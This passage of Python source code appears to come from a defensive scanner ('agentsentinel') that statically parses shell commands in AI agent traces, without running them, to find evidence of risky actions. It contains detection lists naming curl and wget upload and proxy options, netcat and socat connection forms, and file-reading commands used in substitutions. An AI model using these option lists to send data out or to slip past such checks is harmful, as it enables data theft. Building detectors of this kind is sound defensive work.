"""Extract literal command evidence without running a shell or Python code."""

import ast
import base64
import fnmatch
import operator
import posixpath
import re
import shlex
import signal
from bisect import bisect_left
from collections.abc import Callable, Iterator
from contextlib import suppress
from contextvars import ContextVar, Token
from dataclasses import dataclass, replace
from dataclasses import field as _field
from io import StringIO
from itertools import accumulate, pairwise
from typing import Self
from urllib.parse import urlsplit

from agentsentinel.trace import COMMAND_FIELDS, Step
from agentsentinel.trace import SHELL_TOOLS as SHELL_TOOLS

_SEPARATORS = ";&|()\n"
_SHELL_PUNCTUATION = _SEPARATORS + "<>"
_SHELL_OPTION_END = frozenset({"-", "--"})
_SHELL_LONG_OPTIONS_WITH_VALUE = frozenset({"--rcfile", "--init-file"})
_INFORMATION_OPTIONS = frozenset({"--help", "--version"})
_BASH_LONG_OPTIONS = _SHELL_LONG_OPTIONS_WITH_VALUE | {
    "--debug",
    "--debugger",
    "--dump-po-strings",
    "--dump-strings",
    "--login",
    "--noediting",
    "--noprofile",
    "--norc",
    "--posix",
    "--pretty-print",
    "--restricted",
    "--verbose",
}
_BASH_SET_FLAGS = frozenset("abefhkmnptuvxBCEHPT")
_BASH_SET_OPTIONS = frozenset(
    [
        "allexport",
        "braceexpand",
        "emacs",
        "errexit",
        "errtrace",
        "functrace",
        "hashall",
        "histexpand",
        "history",
        "ignoreeof",
        "interactive-comments",
        "keyword",
        "monitor",
        "noclobber",
        "noexec",
        "noglob",
        "nolog",
        "notify",
        "nounset",
        "onecmd",
        "physical",
        "pipefail",
        "posix",
        "privileged",
        "verbose",
        "vi",
        "xtrace",
    ]
)
_BASH_SHOPT_OPTIONS = frozenset(
    [
        "autocd",
        "assoc_expand_once",
        "cdable_vars",
        "cdspell",
        "checkhash",
        "checkjobs",
        "checkwinsize",
        "cmdhist",
        "compat31",
        "compat32",
        "compat40",
        "compat41",
        "compat42",
        "compat43",
        "compat44",
        "complete_fullquote",
        "direxpand",
        "dirspell",
        "dotglob",
        "execfail",
        "expand_aliases",
        "extdebug",
        "extglob",
        "extquote",
        "failglob",
        "force_fignore",
        "globasciiranges",
        "globskipdots",
        "globstar",
        "gnu_errfmt",
        "histappend",
        "histreedit",
        "histverify",
        "hostcomplete",
        "huponexit",
        "inherit_errexit",
        "interactive_comments",
        "lastpipe",
        "lithist",
        "localvar_inherit",
        "localvar_unset",
        "login_shell",
        "mailwarn",
        "no_empty_cmd_completion",
        "nocaseglob",
        "nocasematch",
        "noexpand_translation",
        "nullglob",
        "patsub_replacement",
        "progcomp",
        "progcomp_alias",
        "promptvars",
        "restricted_shell",
        "shift_verbose",
        "sourcepath",
        "varredir_close",
        "xpg_echo",
    ]
)
_DEFAULT_SHOPT_OPTIONS = frozenset(
    {
        "checkwinsize",
        "cmdhist",
        "complete_fullquote",
        "extquote",
        "force_fignore",
        "globasciiranges",
        "globskipdots",
        "hostcomplete",
        "interactive_comments",
        "patsub_replacement",
        "progcomp",
        "promptvars",
        "sourcepath",
    }
)
_TRACKED_SET_OPTIONS = {"errexit", "monitor", "noexec", "pipefail"}
_DEFAULT_SET_OPTIONS = frozenset({"braceexpand", "hashall", "interactive-comments"})
_PYTHON = re.compile(r"(?:python(?:3(?:\.\d+)?)?|pypy(?:3(?:\.\d+)?)?|py)")
_REMOTE = re.compile(r"(?:[\w.-]+@)?(\[[0-9a-f:]+\]|[\w.-]+):[^\s]+", re.I)
_EXPANSION = re.compile(r"\$\{|\$\w|\x60")
_PATH_FUNCTIONS = frozenset({"shutil.rmtree", "os.remove", "os.unlink"})

_CURL_PAYLOAD = {
    "-d",
    "-F",
    "-T",
    "--data",
    "--data-ascii",
    "--data-binary",
    "--data-raw",
    "--data-urlencode",
    "--form",
    "--form-string",
    "--json",
    "--upload-file",
}
_WGET_PAYLOAD = {"--post-data", "--post-file", "--body-data", "--body-file"}
_CURL_VALUES = _CURL_PAYLOAD | {
    "-A",
    "-b",
    "-c",
    "-e",
    "-H",
    "-K",
    "-m",
    "-o",
    "-u",
    "-w",
    "-x",
    "-X",
    "-U",
    "--connect-timeout",
    "--connect-to",
    "--config",
    "--cookie",
    "--cookie-jar",
    "--header",
    "--max-time",
    "--output",
    "--noproxy",
    "--output-dir",
    "--preproxy",
    "--proxy",
    "--proxy-user",
    "--referer",
    "--request",
    "--resolve",
    "--socks4",
    "--socks4a",
    "--socks5",
    "--socks5-hostname",
    "--url",
    "--user",
    "--user-agent",
    "--write-out",
}
_WGET_VALUES = _WGET_PAYLOAD | {
    "-e",
    "-O",
    "-o",
    "-P",
    "-U",
    "--directory-prefix",
    "--execute",
    "--header",
    "--method",
    "--output-document",
    "--output-file",
    "--referer",
    "--user-agent",
}
_SCP_VALUES = {
    "-c",
    "-D",
    "-F",
    "-i",
    "-J",
    "-l",
    "-o",
    "-P",
    "-S",
    "-X",
}
_RSYNC_VALUES = {
    "-e",
    "--exclude",
    "--exclude-from",
    "--include",
    "--include-from",
    "--port",
    "--rsh",
}
_NC_VALUES = {"-i", "-p", "-s", "-w", "-m", "-q", "-W", "-X", "-x"}
# The request goes to the proxy first; ``--connect-to`` and ``--resolve``
# send it to another address than the URL names.
_CURL_PROXY_OPTIONS = frozenset(
    {
        "-x",
        "--proxy",
        "--preproxy",
        "--socks4",
        "--socks4a",
        "--socks5",
        "--socks5-hostname",
    }
)
_WGET_PROXY_SETTINGS = frozenset({"http_proxy", "https_proxy", "ftp_proxy"})
# Curl honors lowercase ``http_proxy`` only; the other names in either case.
_CURL_PROXY_VARIABLES = {
    "http": ("http_proxy", "all_proxy", "ALL_PROXY"),
    "https": ("https_proxy", "HTTPS_PROXY", "all_proxy", "ALL_PROXY"),
}
_WGET_PROXY_VARIABLES = {"http": ("http_proxy",), "https": ("https_proxy",)}
_SOCAT_CONNECT = re.compile(
    r"(?:TCP|UDP|SCTP|DCCP|UDPLITE|OPENSSL|SSL|DTLS|OPENSSL-DTLS)[46]?"
    r"(?:-CONNECT|-SENDTO|-CLIENT|-DATAGRAM)?"
    r"|SOCKS4A?|SOCKS5(?:-CONNECT)?|PROXY(?:-CONNECT)?",
    re.I,
)
_REDIRECTS = {"<", "<<", "<<<", ">", ">>", "<>", ">|", "&>", ">&", "<&"}
_FD_REDIRECT = re.compile(
    r"([0-9]+(?:\\\n[0-9]*)*)"
    r"(<(?:\\\n)*<(?:\\\n)*<|<(?:\\\n)*<|<>|<&|<|>>|>\||>&|>)(?![<>&])"
)
_READERS = frozenset(
    {
        "awk",
        "base64",
        "bat",
        "cat",
        "cut",
        "diff",
        "grep",
        "head",
        "hexdump",
        "iconv",
        "jq",
        "less",
        "more",
        "nl",
        "od",
        "paste",
        "rev",
        "sed",
        "sort",
        "strings",
        "tac",
        "tail",
        "type",
        "xxd",
    }
)
_READ_NAMES = "cat|head|tail|type|base64|nl|od|xxd|strings|less|more|bat|tac"
_SUBSTITUTED_READ = re.compile(
    rf"(?:\$\(|<\(|`)\s*(?:(?:sudo|command|busybox)\s+)*(?:[\w./\\-]+/)?"
    rf"(?:{_READ_NAMES})\s+([^)`\n]*)",
    re.IGNORECASE,
)

_DOLLAR_ANGLE_READ = re.compile(r"\$\(\s*<\s*([^)\n]+?)\s*\)")
_SUBSTITUTED_TRANSFORM = re.compile(
    r"(?:\$\(|<\(|`)\s*(?:(?:sudo|command|busybox)\s+)*(?:[\w./\\-]+/)?"
    r"(?:gzip|bzip2|xz|zstd|zip|tar|openssl|cpio|split)\b([^)`\n]*)",
    re.IGNORECASE,
)
_HEAD_VALUES = {"-n", "-c", "--lines", "--bytes"}
_ENV_WRAPPERS = frozenset(
    {"busybox", "nice", "nohup", "time", "ionice", "setsid", "builtin"}
)
_SHELLS = frozenset({"ash", "bash", "dash", "ksh", "sh", "zsh"})
_LIST_END = frozenset({";", "\n", "&", "&&", "||"})
_PIPES = frozenset({"|", "|&"})
_CASE_TERMINATORS = frozenset({";;", ";&", ";;&"})
_WORD_STOP = _LIST_END | _PIPES | frozenset({"(", ")"})
_DIRECTORY_COMMANDS = frozenset({"cd", "pushd", "popd"})
_HYBRID_SCRIPT_HEADS = _READERS | _DIRECTORY_COMMANDS | {"command"}
_SYSTEM_EXECUTABLE_DIRS = frozenset({"/bin", "/sbin", "/usr/bin", "/usr/sbin"})
_COPY_PROGRAMS = frozenset({"cp", "mv", "install", "rsync"})
_HYBRID_READERS = _READERS | _COPY_PROGRAMS
_NON_LITERAL = frozenset("$`~*?[]{}\0")
_WRITE_REDIRECTS = frozenset({">", ">>", ">|", "&>"})
_HYBRID_REDIRECTS = _WRITE_REDIRECTS | {"&>>", ">&", "<", "<>", "<<<", "<&"}
_SUBSTITUTION_OPENERS = ("$(", "`", "<(", ">(")
_TAR_CLUSTER = frozenset("ctxzjfJkvhpP")
_COMPRESS_SUFFIX = {"gzip": ".gz", "bzip2": ".bz2", "xz": ".xz", "zstd": ".zst"}
# Drive-letter paths only. A Unix escape such as `c\at` or `conf\ig` is not
# one of these; shlex drops that backslash, which is what bash does.
_WINDOWS_PATH = re.compile(r"[A-Za-z]:\\(?:[^\\/\s\"']+\\)*[^\\/\s\"']*")
_SHELL_NAME = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)")
_VARIABLE_NAME = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")
_CONDITIONAL_PARAMETER = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)(:?)([-+=])")
_SHELL_WORD_BREAKS = frozenset(_SEPARATORS + " \t\r<>")
_HEREDOC_REDIRECT = re.compile(
    r"""<(?:\\\n)*<(?P<tabs>(?:(?:\\\n)*-)?)(?:[ \t]|\\\n)*"""
    r"""(?P<word>(?:'[^']*'|"(?:[^"\\\n]|\\[\s\S])*"|"""
    r"""\\[\s\S]|[^ \t\r\n'"\\();&|<>])+)(?=$|[ \t\r\n();&|<>])"""
)
_PYTHON_HEREDOC = re.compile(
    r"(?:^|[;&|\n])\s*(?:[\w./]+/)?python(?:3(?:\.\d+)?)?[ \t]+"
    r"<<-?[ \t]*(?P<q>['\"]?)(?P<word>[A-Za-z_]\w*)(?P=q)[ \t]*\n"
    r"(?P<body>.*?)\n(?P=word)[ \t]*(?:\n|$)",
    re.IGNORECASE | re.DOTALL,
)
_NESTED_SHELL_DEPTH = 8
_QUOTE_REPAIR_LIMIT = 8

# A missing key has an unknown inherited value. None records an explicit unset.
_Assignments = dict[str, str | None]


@dataclass
class ShellScope:
    """Assignments and directory that persist for one ``evaluate_rules`` call.

    A shell binding is visible to later commands in the same trace. ``cd`` and
    ``pushd`` move the directory later relative paths use. ``files`` remembers
    literal text a write put at a path, so a later ``tar -T`` or ``curl -K``
    can see it. The scope does not cross ``scan`` calls.
    """

    assignments: _Assignments = _field(default_factory=dict)
    cwd: str = ""
    anchor: str = ""
    files: dict[str, str] = _field(default_factory=dict)


_SCOPE: ContextVar[ShellScope | None] = ContextVar(
    "agentsentinel_shell_scope", default=None
)


def activate_scope(scope: ShellScope) -> Token[ShellScope | None]:
    return _SCOPE.set(scope)


def restore_scope(token: Token[ShellScope | None]) -> None:
    _SCOPE.reset(token)


def scope_cwd() -> str:
    scope = _SCOPE.get()
    return scope.cwd if scope is not None else ""


def remember_file(path: str, text: str) -> None:
    """Remember literal bytes written to ``path`` for later commands."""
    scope = _SCOPE.get()
    if scope is None or not path or not path.startswith("/"):
        return
    scope.files[posixpath.normpath(path)] = text


def _scope_file(path: str, cwd: str = "") -> str:
    scope = _SCOPE.get()
    if scope is None or not path:
        return ""
    return scope.files.get(_resolve_path(path, cwd), "")


def shell_commands(step: Step) -> Iterator[list[str]]:
    if step.family_name not in SHELL_TOOLS:
        return
    for command, _cwd in iter_shell_commands(step, scope_cwd()):
        yield command


def _fold_windows_paths(value: str) -> str:
    return _WINDOWS_PATH.sub(lambda match: match.group(0).replace("\\", "/"), value)


_ASSIGN_WORD = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)(=|\+=)(.*)$", re.DOTALL)
_ASSIGN_PREFIX = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*\+?=")
_ELEMENT_WORD = re.compile(r"^([A-Za-z_][A-Za-z0-9_]*)\[(\d+)\]=(.*)$", re.DOTALL)
_ARRAY_GLOB = frozenset("*?[{")
_TIMING_WORD = re.compile(r"t(?:\\\n)*i(?:\\\n)*m(?:\\\n)*e(?:\\\n)*")
_TIMING_OPTION = re.compile(r"-(?:\\\n)*p(?:\\\n)*")
_CONDITIONAL_DELIMITER = re.compile(
    r"(?:\[(?:\\\n)*\[|\](?:\\\n)*\])(?:\\\n)*(?=$|[ \t\r\n();&|<>])"
)
_CONDITIONAL_PATTERN_START = re.compile(
    r"(?P<operator>=(?:\\\n)*[=~]?|!(?:\\\n)*=)"
    r"(?=$|[ \t\r\n();&|<>]|\\\n)(?:[ \t\r]|\\\n)*"
)
_CONDITIONAL_COMMAND_PREFIX = re.compile(
    r"(?:if|then|elif|else|while|until|do|"
    rf"{_TIMING_WORD.pattern}|{_TIMING_OPTION.pattern}"
    r"|--|!|\{|function|coproc)"
    r"(?=$|[ \t\r\n();&|<>])"
)
_ANSI_SIMPLE = {
    "a": "\a",
    "b": "\b",
    "e": "\x1b",
    "f": "\f",
    "n": "\n",
    "r": "\r",
    "t": "\t",
    "v": "\v",
    "\\": "\\",
    "'": "'",
    '"': '"',
}


@dataclass
class _Piece:
    """One pipeline stage, either a simple command or a grouped list."""

    kind: str
    words: list[str]
    body: list[tuple[str, "_Pipeline"]] = _field(default_factory=list)
    pipe_stderr: bool = False
    # Compound commands keep their clauses here. Each entry is a condition
    # list plus the body that runs when that condition is taken. ``alternate``
    # is the ``else`` list. ``patterns`` is ``(patterns, body, separator)``.
    clauses: list[
        tuple[list[tuple[str, "_Pipeline"]], list[tuple[str, "_Pipeline"]]]
    ] = _field(default_factory=list)
    alternate: list[tuple[str, "_Pipeline"]] = _field(default_factory=list)
    patterns: list[tuple[list[str], list[tuple[str, "_Pipeline"]], str]] = _field(
        default_factory=list
    )
    saw_in: bool = False
    redirects: list[str] = _field(default_factory=list)
    # ``for NAME`` / ``select NAME``: the loop variable, and whether it is select.
    loop_name: str = ""
    select: bool = False


@dataclass
class _Pipeline:
    pieces: list[_Piece]
    negated: bool


class _DescriptorRedirect(str):
    """A redirect operator with an explicit descriptor attached in the script."""

    descriptor: str

    def __new__(cls, operator: str, descriptor: str) -> "_DescriptorRedirect":
        redirect = super().__new__(cls, operator)
        redirect.descriptor = descriptor.lstrip("0") or "0"
        return redirect


class _LiteralRedirect(str):
    """An argument whose text equals a redirect operator."""


class _DescriptorTarget(str):
    """A duplication operand with the syntax retained after quote removal."""

    move: bool
    unresolved: bool

    def __new__(
        cls, value: str, *, move: bool, unresolved: bool
    ) -> "_DescriptorTarget":
        target = super().__new__(cls, value)
        target.move = move
        target.unresolved = unresolved
        return target


class _AmbiguousTarget(str):
    """A redirect target with an unquoted brace list: Bash's ambiguous redirect."""


class _ArgvWord(_LiteralRedirect):
    """An argv word with its position before launcher expansion."""

    argv_index: int

    def __new__(cls, word: str, index: int) -> "_ArgvWord":
        argument = super().__new__(cls, word)
        argument.argv_index = index
        return argument


class _ArithmeticExpression(str):
    """The original expression of a shell arithmetic command."""


class _ArrayAssignment(str):
    """A compound array assignment retained as a single shell word.

    ``elements`` holds the lexed words between the parentheses, so a quoted
    element that contains a space stays one element.
    """

    elements: tuple[str, ...] | None = None

    def __new__(
        cls, word: str, elements: tuple[str, ...] | None = None
    ) -> "_ArrayAssignment":
        assignment = super().__new__(cls, word)
        assignment.elements = elements
        return assignment


class _JoinedSyntaxToken(str):
    """A syntax token immediately following another token without whitespace."""


class _HeredocBody(str):
    """A here-document delimiter with its input for the execution pass."""

    body: str | None
    replacement_script: str | None

    def __new__(
        cls, delimiter: str, body: str | None, replacement_script: str | None
    ) -> "_HeredocBody":
        word = super().__new__(cls, delimiter)
        word.body = body
        word.replacement_script = replacement_script
        return word


class _ShellExpansion(str):
    """An expansion kept intact until the containing command is reached."""

    source: str
    quote: str

    def __new__(cls, expansion: str, source: str, quote: str) -> Self:
        word = super().__new__(cls, expansion)
        word.source = source
        word.quote = quote
        return word


class _ShellSubstitution(_ShellExpansion):
    """Unknown expanded word with an executable shell body."""

    @property
    def body(self) -> str:
        return self.source[1 if self.source.startswith("`") else 2 : -1]


class _FoldedSubstitution(_ShellSubstitution):
    """An empty token marker for a successful, already folded expansion."""

    conditions: tuple[tuple[str, str, str], ...]

    def __new__(
        cls, conditions: tuple[tuple[str, str, str], ...]
    ) -> "_FoldedSubstitution":
        word = super().__new__(cls, "", "", "")
        word.conditions = conditions
        return word


class _ConditionalParameter(_ShellExpansion):
    """A default or alternate parameter word that may contain substitutions."""


class _SyntaxParameter(_ShellExpansion):
    """A complete braced parameter word retained during syntax checking."""


class _ArithmeticExpansion(_ShellExpansion):
    """An arithmetic word that may contain command substitutions."""


class _HybridWord(str):
    """A word with shell expansions in an otherwise literal argv."""

    shell_text: str
    unquoted_expansion: bool

    def __new__(
        cls, value: str, shell_text: str, *, unquoted_expansion: bool
    ) -> "_HybridWord":
        word = super().__new__(cls, value)
        word.shell_text = shell_text
        word.unquoted_expansion = unquoted_expansion
        return word


def _uses_descriptor(option: str, descriptor: str) -> bool:
    return (
        not isinstance(option, _DescriptorRedirect) or option.descriptor == descriptor
    )


def _redirects_stdout(option: str) -> bool:
    return option in _WRITE_REDIRECTS and _uses_descriptor(option, "1")


def _output_routes(words: list[str]) -> tuple[str | None, str]:
    """Resolve output descriptors in order. None denotes the inherited stdout."""
    routes: dict[str, str | None] = {"1": None}
    for option, value in command_arguments(words, set()):
        if not value or (option not in _WRITE_REDIRECTS and option != ">&"):
            continue
        descriptor = (
            option.descriptor if isinstance(option, _DescriptorRedirect) else "1"
        )
        if option == ">&":
            if value.isascii() and value.isdecimal():
                routes[descriptor] = routes.get(value.lstrip("0") or "0", "")
            elif value == "-":
                routes[descriptor] = ""
        else:
            routes[descriptor] = value
            if option == "&>":
                routes["2"] = value
    return routes["1"], routes.get("2") or ""


def _ansi_escape(value: str, index: int, *, ansi_c: bool = False) -> tuple[str, int]:
    """Decode one ANSI-C escape starting at the backslash. Return char and index."""
    if index + 1 >= len(value):
        return "\\", index + 1
    nxt = value[index + 1]
    if nxt in _ANSI_SIMPLE:
        return _ANSI_SIMPLE[nxt], index + 2
    if nxt in {"x", "u", "U"}:
        width = {"x": 2, "u": 4, "U": 8}[nxt]
        end = index + 2
        while end < min(len(value), index + 2 + width) and value[end] in (
            "0123456789abcdefABCDEF"
        ):
            end += 1
        if end > index + 2 and (point := int(value[index + 2 : end], 16)) <= 0x10FFFF:
            return chr(point), end
    if nxt == "c" and index + 2 < len(value):
        return chr(ord(value[index + 2]) & 0x1F), index + 3
    if nxt in "01234567":
        end = index + 1
        while end < len(value) and end < index + 4 and value[end] in "01234567":
            end += 1
        point = int(value[index + 1 : end], 8)
        return chr(point & 0xFF if ansi_c else point), end
    return value[index : index + 2] if ansi_c else nxt, index + 2


def _decode_printf_escapes(value: str) -> str:
    parts: list[str] = []
    index = 0
    while index < len(value):
        if value[index] == "\\" and index + 1 < len(value):
            char, index = _ansi_escape(value, index)
            parts.append(char)
            continue
        parts.append(value[index])
        index += 1
    return "".join(parts)


def _apply_printf(
    fmt: str, args: list[str], *, allow_plain_b: bool = False
) -> str | None:
    """Render supported conversions, repeating the format for surplus arguments."""
    parts: list[str] = []
    cursor = 0
    while True:
        start = cursor
        index = 0
        while index < len(fmt):
            if fmt[index] != "%":
                parts.append(fmt[index])
                index += 1
                continue
            conversion = fmt[index + 1 : index + 2]
            index += 2
            if conversion == "%":
                parts.append("%")
                continue
            # A partial repeat supplies empty strings for its missing operands.
            if cursor >= len(args) and start == 0:
                return None
            arg = args[cursor] if cursor < len(args) else ""
            if conversion == "s":
                parts.append(arg)
            elif (
                conversion == "b"
                and allow_plain_b
                and re.fullmatch(r"(?:[^\\]|\\[0-7]{1,3})*", arg)
            ):
                parts.append(_decode_printf_escapes(arg))
            else:
                return None
            cursor += 1
        if cursor == start or cursor >= len(args):
            return "".join(parts)


def _fd_number(value: str | None) -> str | None:
    """Decimal file descriptor, with leading zeros removed. ``-`` is not one."""
    if not value or not value.isascii() or not value.isdecimal():
        return None
    return value.lstrip("0") or "0"


def _printf_redirect_fd(operator: str) -> str:
    """Descriptor a redirect applies to. Omitted input fds are stdin."""
    if isinstance(operator, _DescriptorRedirect):
        return operator.descriptor
    if str(operator) in {"<", "<<", "<<<", "<>", "<&"}:
        return "0"
    return "1"


def _printf_keeps_stdout(operator: str, target: str | None) -> bool:
    """True when a redirect does not capture the stdout ``$(...)`` reads.

    Input redirects leave that pipe alone, except a read-only open of fd 1
    (``1<``, ``1<<``, ``1<<<``), which replaces it. ``<>`` opens read-write
    and bash still delivers printf's text to the substitution, including
    ``1<>``. Duplicating stdout onto itself (``>&1``, ``1>&1``) also leaves
    the pipe in place. ``<&`` is an input dup: it keeps stdout unless it
    closes fd 1 or retargets fd 1, and a non-numeric target is an ambiguous
    redirect that does not run.
    """
    kind = str(operator)
    source = _printf_redirect_fd(operator)
    if kind == ">&":
        duplicated = _fd_number(target)
        if source in {"", "1"}:
            return duplicated == "1"
        return target in {None, "-"} or duplicated is not None
    if kind == "<&":
        duplicated = _fd_number(target)
        if duplicated is None and target != "-":
            return False
        if source == "1":
            return duplicated == "1"
        return True
    if kind in {"<", "<<", "<<<"} and source == "1":
        return False
    if kind in {"<", "<<", "<<<", "<>"}:
        return True
    if source in {"", "1"}:
        return False
    return kind in _WRITE_REDIRECTS


def _printf_redirect_target(target: str, token: str | None) -> str:
    """Re-emit a redirect target without freezing expansions.

    ``shlex.quote`` is right for a literal path. A ``$`` or backtick that is
    still in the lexer token expands; quoting it would hide ``<$F`` after
    ``F=./config``. A dollar sign from a single-quoted literal is only in the
    restored word, so it stays quoted.
    """
    source = token if token is not None else target
    if any(char in source for char in "$`"):
        if any(char.isspace() for char in target) or any(
            char in target for char in "\"'\\|&;()<>"
        ):
            escaped = target.replace("\\", "\\\\").replace('"', '\\"')
            return f'"{escaped}"'
        return target
    return shlex.quote(target)


def _printf_stdin_suffix(
    operator: str, target: str | None, token: str | None = None
) -> str:
    """Shell text that keeps an fd-0 ``<`` / ``<>`` read after printf is folded."""
    kind = str(operator)
    if kind not in {"<", "<>"} or not target:
        return ""
    if _printf_redirect_fd(operator) not in {"", "0"}:
        return ""
    return f" {kind}{_printf_redirect_target(target, token)}"


# Identity of the pipe ``$(...)`` reads. Copies compare with ``is``.
_SUBSTITUTION_PIPE = object()


class _PrintfFds:
    """Descriptor table for one command inside a substitution.

    Folding is valid only when every redirect succeeds and fd 1 is still the
    substitution pipe. A self-dup (``N<&N`` or ``N>&N``, including a move
    ``N-``) succeeds even when N is closed and does not close it. ``<>`` on
    fd 1 leaves that pipe in place; bash still delivers printf's text.
    """

    def __init__(self) -> None:
        self._open: dict[str, object] = {
            "0": object(),
            "1": _SUBSTITUTION_PIPE,
            "2": object(),
        }
        self.failed = False

    def keeps_stdout(self) -> bool:
        return not self.failed and self._open.get("1") is _SUBSTITUTION_PIPE

    def apply(
        self, operator: str, target: str | None, *, process: bool = False
    ) -> bool:
        if self.failed:
            return False
        kind = str(operator)
        dest = _printf_redirect_fd(operator)
        if kind in {"<&", ">&"}:
            return self._duplicate(dest, target, kind)
        if kind in {"&>", "&>>"}:
            opened = object()
            self._open["1"] = opened
            self._open["2"] = opened
            return True
        if process or kind in {"<", "<<", "<<<", "<>", ">", ">>", ">|"}:
            # Read-write on fd 1 does not replace the substitution pipe.
            if kind == "<>" and dest == "1" and not process:
                return True
            self._open[dest] = object()
            return True
        self.failed = True
        return False

    def _duplicate(self, dest: str, target: str | None, kind: str) -> bool:
        if target is None:
            self.failed = True
            return False
        if target == "-":
            self._open.pop(dest, None)
            return True
        move = (
            target.move
            if isinstance(target, _DescriptorTarget)
            else target.endswith("-")
        )
        source = _fd_number(target[:-1] if move else target)
        if source is None:
            # ``>&file`` on stdout sends both stdout and stderr to the file.
            # Any other descriptor makes that form an ambiguous redirect.
            if kind == ">&" and dest == "1":
                opened = object()
                self._open["1"] = opened
                self._open["2"] = opened
                return True
            self.failed = True
            return False
        if source == dest:
            return True
        if source not in self._open:
            self.failed = True
            return False
        self._open[dest] = self._open[source]
        if move:
            self._open.pop(source, None)
        return True


def _process_source(token: str | None, literals: dict[str, str]) -> str | None:
    """Original ``<(...)`` text when the redirect target is exactly that."""
    if token is None:
        return None
    expansion = literals.get(token)
    if isinstance(expansion, _ShellSubstitution) and expansion.source.startswith("<("):
        return expansion.source
    return None


def _process_stdin_suffix(operator: str, source: str) -> str:
    """Re-emit a process substitution without gluing it into ``<<``."""
    kind = str(operator)
    descriptor = _printf_redirect_fd(operator)
    if descriptor in {"", "0"}:
        return f" {kind} {source}"
    return f" {descriptor}{kind} {source}"


@dataclass(frozen=True)
class _Heredoc:
    delimiter: str
    literal: bool
    tabs: bool

    def input_text(self, body: str) -> str:
        if not self.literal:
            body = _join_heredoc_lines(body)
        return re.sub(r"(?m)^\t+", "", body) if self.tabs else body

    def find_end(self, value: str, start: int) -> tuple[int, int] | None:
        """Return the body end and the index after the logical delimiter line."""
        pieces: list[str] = []
        line_start = start
        while start < len(value):
            newline = value.find("\n", start)
            end = newline if newline != -1 else len(value)
            line = value[start:end]
            start = newline + 1 if newline != -1 else end
            if (
                not self.literal
                and newline != -1
                and line.endswith("\\")
                and _continues_shell_line(line)
            ):
                pieces.append(line[:-1])
                continue
            pieces.append(line)
            logical = "".join(pieces)
            if (logical.lstrip("\t") if self.tabs else logical) == self.delimiter:
                return line_start, start
            pieces.clear()
            line_start = start
        return None


def _heredoc_redirect(value: str, index: int) -> tuple[_Heredoc, int] | None:
    preceding = index
    while preceding >= 2 and value[preceding - 2 : preceding] == "\\\n":
        preceding -= 2
    if value[preceding - 1 : preceding] == "<":
        return None
    redirect = _HEREDOC_REDIRECT.match(value, index)
    if redirect is None:
        return None
    word = _join_heredoc_lines(redirect["word"], respect_quotes=True)
    if not word or word.startswith("#"):
        return None
    delimiter = shlex.split(word)[0]
    literal = any(char in word for char in "'\"\\")
    return _Heredoc(delimiter, literal, bool(redirect["tabs"])), redirect.end()


def _join_heredoc_lines(value: str, *, respect_quotes: bool = False) -> str:
    """Drop backslash-newline continuations. Single quotes keep both characters."""
    if not respect_quotes:
        return re.sub(
            r"\\([\\\n])", lambda match: "" if match[1] == "\n" else match[0], value
        )
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    while index < length:
        char = value[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if char == "\\" and index + 1 < length:
            nxt = value[index + 1]
            if nxt == "\n":
                index += 2
                continue
            parts.append(char + nxt)
            index += 2
            continue
        if char == "'" and not double:
            single = True
        elif char == '"':
            double = not double
        parts.append(char)
        index += 1
    return "".join(parts)


def _heredoc_expansions(body: str) -> str:
    """Keep command substitutions in an unquoted here-document body."""
    body = _join_heredoc_lines(body)
    parts: list[str] = []
    index = 0
    length = len(body)
    while index < length:
        if body[index] == "\\" and index + 1 < length:
            index += 2
            continue
        if body.startswith("$((", index):
            # Arithmetic itself is data here, but its command substitutions run.
            index += 3
            continue
        if body.startswith("$(", index):
            end = _balanced_paren(body, index + 1)
            if end is None:
                parts.append(body[index:])
                break
            parts.append(body[index:end])
            index = end
            continue
        if body[index] == "`":
            backticks = _BACKTICK_BODY.match(body, index)
            if backticks is None:
                parts.append(body[index:])
                break
            parts.append(backticks.group(0))
            index = backticks.end()
            continue
        index += 1
    return " ".join(parts)


def _text_follows_heredoc(value: str, index: int) -> bool:
    """True when the next command must stay on its own line."""
    length = len(value)
    while index < length and value[index] in " \t\r":
        index += 1
    return index < length and value[index] != ")"


def _queue_heredoc_body(
    plan: "_HeredocPlan",
    number: int,
    body: str,
    heredoc: "_Heredoc",
    scripts: list[str],
    residues: list[str],
    dirs: "_Dirs | None",
    depth: int,
) -> None:
    """Keep a body that a shell reads, or the expansions of a data body."""
    if number in plan.scripts:
        if number in plan.replacements:
            return
        kept = body
        reads = plan.scripts[number]
        if reads and not heredoc.literal:
            kept = _join_heredoc_lines(kept)
        if heredoc.tabs:
            kept = re.sub(r"(?m)^\t+", "", kept)
        for read in reads:
            kept, _ok = read.consume(kept)
        if not kept.strip():
            return
        cleaned = _strip_heredoc_bodies(kept, dirs, depth)
        if number in plan.functions:
            # The here-document is the function's stdin at the call, not now.
            # The closing brace needs its own line so the next command is not
            # glued to it (``}false`` would hide the ``false`` guard).
            scripts.append(f"{plan.functions[number]}() {{\n{cleaned}\n}}\n")
        else:
            scripts.append(cleaned)
        return
    if not heredoc.literal and (residue := _heredoc_expansions(body)):
        residues.append(residue)


def _strip_heredoc_bodies(
    value: str,
    dirs: "_Dirs | None" = None,
    depth: int = 0,
    *,
    syntax_only: bool = False,
) -> str:
    """Drop here-document bodies that are stdin data, not shell commands.

    A quoted delimiter suppresses expansion, so the body is discarded. An
    unquoted body keeps command substitutions, which bash still runs, on the
    delimiter's line. A newline is reinserted only when another command
    follows the terminator; otherwise that command would be glued to the
    delimiter, or a printf inside ``$(...)`` would keep a separating newline
    and refuse to fold. Keep each body that supplies a shell's script input.
    """
    parts: list[str] = []
    index = 0
    length = len(value)
    single = False
    double = False
    word_start = True
    pending: list[tuple[_Heredoc, int]] = []
    header_start = 0
    header_prefix = ""
    earlier_bodies: list[str | None] = []
    planning_dirs: _Dirs | None = None
    while index < length:
        char = value[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if (
            char == "\\"
            and index + 1 < length
            and (not double or value[index + 1] in '"\\$`\n')
        ):
            parts.append(value[index : index + 2])
            if value[index + 1] != "\n":
